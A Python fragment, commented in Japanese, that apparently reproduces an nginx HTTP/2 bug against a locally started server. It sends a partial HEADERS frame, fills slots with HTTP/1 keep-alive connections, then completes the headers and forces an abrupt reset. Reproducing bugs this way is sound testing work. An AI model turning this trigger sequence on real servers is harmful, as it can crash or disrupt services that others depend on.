import socket
import struct
import time
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

def _attempt(binary, prefix, conf_path, nkeep):
    h2s = None
    keep = []
    try:
        _start_nginx(binary, prefix, conf_path)
        # 1) HTTP/2: preface + SETTINGS + HEADERS フレームの先頭 1 バイトのみ
        h2s = _h2_connect(HOST_DEFAULT, P_H2)
        block = _encode_headers([(":method", "GET"), (":path", "/"),
                                 (":scheme", "https"), (":authority", "localhost")])
        head = _frame(0x1, 0x5, 1, block)  # END_STREAM|END_HEADERS
        h2s.sendall(PREFACE + _frame(0x4, 0, 0) + head[:1])
        time.sleep(0.03)
        # 2) HTTP/1 keep-alive でスロットを埋める
        keep = _make_keepalives(nkeep)
        time.sleep(0.05)
        # 3) 残りの HEADERS を送って即 RST
        h2s.sendall(head[1:])
        h2s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
        h2s.close()
        h2s = None
        time.sleep(0.35)
    finally:
        if h2s is not None:
            try:
                h2s.close()
            except OSError:
                pass
        for s in keep:
            try:
                s.close()
            except OSError:
                pass
        _stop_nginx(prefix)
        time.sleep(0.05)
